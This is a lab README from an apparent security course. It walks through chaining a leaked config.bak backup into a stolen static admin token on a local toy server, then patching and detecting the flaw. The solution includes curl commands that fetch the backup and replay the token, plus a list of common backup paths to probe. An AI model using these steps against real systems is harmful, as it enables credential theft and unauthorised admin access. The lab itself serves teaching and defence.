# Lab 18a — The attack chain: leaked backup → stolen token → the flag

**Difficulty:** ★★☆☆ · **Time:** 45–75 min · **Port:** 21010 · **Deps:** Python 3 stdlib

> Real intrusions are rarely one exploit. They are a **chain** of unremarkable
> weaknesses, each useless alone, that line up into a path. This lab is the
> smallest honest version: an information disclosure (a backup file served by
> mistake) feeds a broken-access-control flaw (an API that trusts a static
> token). Neither is "critical" on its own scorecard. Together they read the
> crown-jewel secret. There is **no command execution** anywhere — you don't need
> it, and that's the lesson.

## Goal

Chain two bugs in the toy app to read `GET /admin/flag`:

```
   attacker                      vulnerable app (127.0.0.1:21010)
      │   GET /config.bak?cb=1734        │   (whole web root is served:
      │ ───────────────────────────────►│    the backup sits next to index.html)
      │   200  ADMIN_API_TOKEN=adm_live… │
      │ ◄───────────────────────────────│
      │   GET /admin/flag                │   (admin API trusts the static token)
      │   Authorization: Bearer adm_live…│
      │ ───────────────────────────────►│
      │   200  {"flag":"FLAG{…}"}        │
      │ ◄───────────────────────────────│   ==> chain complete
```

Then patch all three links and prove the flag is unreachable to the attacker but
still reachable to a real authenticated admin.

## Setup

```bash
cd modules/18-offensive-ops-red-team/labs/attack-chain-flag
python3 vulnerable/server.py 21010 &
python3 exploit/exploit.py 21010
# ...later...
kill %1
bash test.sh
```

## Steps

1. Read `vulnerable/server.py`. Two mistakes are deliberate — find both. Where
   does the admin token live, and what else can reach it?
2. In a browser or with `curl`, guess paths a sloppy deploy leaves behind:
   `/config.bak`, `/.env`, `/backup.zip`, `/config.json~`. Which one is served?
3. Pull the token out of the backup and call `/admin/flag` with it.
4. Patch `vulnerable/server.py`'s three weaknesses (compare with `patched/`),
   keeping the admin feature working for a logged-in admin.
5. `bash test.sh` until it prints `PASS`.

<details><summary>Hint 1 — finding the backup</summary>
The static handler serves any path present in its <code>STATIC</code> map, and the
map includes <code>/config.bak</code>. In the real world this is "the deploy copied
the whole app directory, including <code>config.bak</code>, into the web root", or a
proxy that falls through to disk. ATT&CK maps this to reconnaissance plus
<b>T1190</b> (exploit public-facing app) feeding <b>T1552.001</b> (credentials in
files).
</details>

<details><summary>Hint 2 — the broken access control</summary>
<code>/admin/flag</code> checks <code>Authorization: Bearer &lt;token&gt;</code> against a
<i>static</i> secret loaded from config. A static bearer token is a password that
never rotates, is copied into backups and logs, and grants full admin with no
session, no user, no expiry. Possession is authentication — that's the bug.
</details>

<details><summary>Solution</summary>

**Full walkthrough: [SOLUTION.md](SOLUTION.md)**

```bash
# Step 1 — leak the token
curl -s 'http://127.0.0.1:21010/config.bak'
#   ...
#   ADMIN_API_TOKEN = adm_live_7f3c9a1e2b8d4f60

# Step 2 — spend it
curl -s http://127.0.0.1:21010/admin/flag \
     -H 'Authorization: Bearer adm_live_7f3c9a1e2b8d4f60'
#   {"flag": "FLAG{backup_file_leaked_the_admin_token}"}
```

The patch (`patched/server.py`) closes all three links:

| Link | Vulnerable | Patched |
|---|---|---|
| Backup served | whole web root served | **allowlist** of public paths; `/config.bak` → 404 |
| Secret in a file | token in `config` and `config.bak` | token removed from shipped config entirely |
| API trusts a static token | `Bearer == static token` | real **session** (login → signed, expiring cookie); bearer rejected |

</details>

## Why the patch works

Defense in depth: each fix alone breaks the chain, and together they leave no
path. Even if a backup leaks again (fix 1 regresses), there's no token in it (fix
2); even if an old token leaks from somewhere else, the API no longer accepts
one (fix 3). That is the point of layering — you assume each control will
sometimes fail.

**What it does not cover:**

- **Session theft.** If the attacker steals a live session cookie (XSS, a shared
  machine), they're in. `HttpOnly`, `SameSite`, short TTL and binding the session
  to other signals reduce this; see Modules 08 and 09.
- **The admin password.** Fix 3 moves the problem to "can the attacker log in?"
  Weak or reused admin passwords bring you to lab 18b.
- **Other files in the root.** The allowlist fixes `config.bak`; an allowlist you
  forget to maintain rots. Prefer serving static assets from a directory that
  contains *only* public assets, never the app directory.

## Detection idea

This chain is quiet — all `200`s, no errors — but it has a **shape**: one client
reads a backup/config file, then touches an admin endpoint, within a short window.
The server emits a JSON access log (set `ACCESS_LOG=/path/log.jsonl`); lab 18c
writes the detection that fires on that sequence and not on benign traffic. Also
alert on **any** `200` to a backup-suffixed path (`.bak`, `.old`, `.swp`, `~`) —
there is no legitimate reason to serve one.

## Stretch goals

1. Add a fourth link: the admin API has a second endpoint that reflects a `name`
   parameter without encoding. Chain the token → stored XSS → session theft.
   (Keep it in the model; don't build a real payload.)
2. Replace the static token with a **scoped, expiring** token (HMAC over
   `{scope, exp}`), and show that leaking it is time-bounded and least-privilege.
3. Write a tiny "secrets-in-web-root" scanner that an attacker (or your CI) would
   run: request a wordlist of backup suffixes and report any non-404.
